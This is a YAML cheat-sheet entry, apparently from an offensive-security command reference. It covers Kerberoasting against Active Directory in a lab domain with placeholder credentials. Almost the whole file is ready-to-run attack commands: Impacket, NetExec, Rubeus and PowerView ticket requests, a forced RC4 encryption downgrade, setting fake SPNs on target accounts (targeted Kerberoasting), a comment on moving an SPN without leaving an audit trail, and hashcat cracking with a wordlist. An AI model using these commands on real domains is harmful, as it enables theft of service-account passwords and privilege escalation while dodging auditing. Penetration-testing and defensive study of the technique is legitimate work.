---
description: |
  Kerberoasting — request TGS tickets for service accounts with SPNs and crack them offline. Can also set SPNs on vulnerable accounts (targeted Kerberoasting).
commands:
  - have: Credentials
    cmd: |
      # Request TGS tickets for all SPNs (Impacket)
      impacket-GetUserSPNs senshu.local/sec_user:'P@ssw0rd' -dc-ip 10.10.10.27 -request -outputfile hashes.kerberoast
      # with ntpdate
      faketime "$(ntpdate -q 10.10.10.27 | cut -d ' ' -f 1,2)" impacket-GetUserSPNs -request -dc-ip 10.10.10.27 senshu.local/sec_user:'P@ssw0rd'

      # Kerberoasting via NetExec
      nxc ldap 10.10.10.27 -u sec_user -p 'P@ssw0rd' --kerberoasting output.txt

      # Force RC4 downgrade before requesting — produces $krb5tgs$23$ instead of slower AES $krb5tgs$18$
      # Crack RC4: hashcat -m 13100 / AES: hashcat -m 19700
      bloodyAD -d senshu.local -u sec_user -p 'P@ssw0rd' --host 10.10.10.27 set object targetuser msDS-SupportedEncryptionTypes -v 4

      # Crack TGS hashes with hashcat
      hashcat -m 13100 hashes.kerberoast /usr/share/wordlists/rockyou.txt
  - have: SPN
    cmd: |
      # Targeted Kerberoasting — set SPN on a vulnerable account (bloodyAD)
      bloodyAD -d senshu.local -u sec_user -p 'P@ssw0rd' --host 10.10.10.27 set object targetuser servicePrincipalName -v 'HTTP/fakespn.senshu.local'

      # Find SPN-bearing accounts (bloodyAD)
      bloodyAD -d senshu.local -u sec_user -p 'P@ssw0rd' --host 10.10.10.27 get search --filter '(servicePrincipalName=*)'

      # Request TGS for the targeted account
      impacket-GetUserSPNs senshu.local/sec_user:'P@ssw0rd' -dc-ip 10.10.10.27 -request -outputfile targeted.kerberoast

      # Clean up — remove the SPN after obtaining the hash
      bloodyAD -d senshu.local -u sec_user -p 'P@ssw0rd' --host 10.10.10.27 set object targetuser servicePrincipalName

      # Stealth SPN move — relocate existing SPN to attacker account without leaving audit trail on target
      # (useful when target already has an SPN and you want to kerberoast under a different account)
      bloodyAD -d senshu.local -u sec_user -p 'P@ssw0rd' --host 10.10.10.27 msldap addspn sec_user 'HTTP/fakespn.senshu.local'
      bloodyAD -d senshu.local -u sec_user -p 'P@ssw0rd' --host 10.10.10.27 msldap delspn sec_user 'HTTP/fakespn.senshu.local'
  - have: Shell
    cmd: |
      # --- Rubeus ---
      .\Rubeus.exe kerberoast /outfile:hashes.kerberoast /domain:senshu.local
      .\Rubeus.exe kerberoast /outfile:hashes.kerberoast /domain:senshu.local /rc4opsec
      .\Rubeus.exe kerberoast /outfile:hashes.kerberoast /domain:senshu.local /aes
      .\Rubeus.exe kerberoast /user:targetuser /outfile:hashes.kerberoast /domain:senshu.local /simple
      .\Rubeus.exe kerberoast /outfile:hashes.kerberoast /domain:senshu.local /creduser:sec_user /credpassword:'P@ssw0rd'

      # --- AD Module ---
      Get-ADUser -Filter {ServicePrincipalName -ne "$null"} -Properties ServicePrincipalName

      # --- PowerView ---
      Import-Module .\PowerView.ps1
      Get-DomainUser -SPN | Get-DomainSPNTicket -Format Hashcat | Export-Csv -NoTypeInformation kerberoast.csv

      # Targeted Kerberoasting — GenericWrite on user, explicit $Cred (run as different user)
      $SecPassword = ConvertTo-SecureString 'P@ssw0rd' -AsPlainText -Force
      $Cred = New-Object System.Management.Automation.PSCredential('senshu.local\sec_user', $SecPassword)
      Set-DomainObject -Credential $Cred -Identity targetuser -Server DC01.senshu.local -Set @{serviceprincipalname='nonexistent/BLAHBLAH'}
      Get-DomainSPNTicket -Credential $Cred -SPN "nonexistent/BLAHBLAH" | fl
      Set-DomainObject -Credential $Cred -Identity targetuser -Clear serviceprincipalname
phase:
  - Exploitation
target_os:
  - Windows
services:
  - Active_Directory
  - Kerberos
techniques:
  - Kerberoasting
references:
  - https://github.com/fortra/impacket
  - https://github.com/GhostPack/Rubeus
  - https://github.com/CravateRouge/bloodyAD
  - https://seriotonctf.github.io/BloodyAD-Cheatsheet/
  - https://www.netexec.wiki/
---
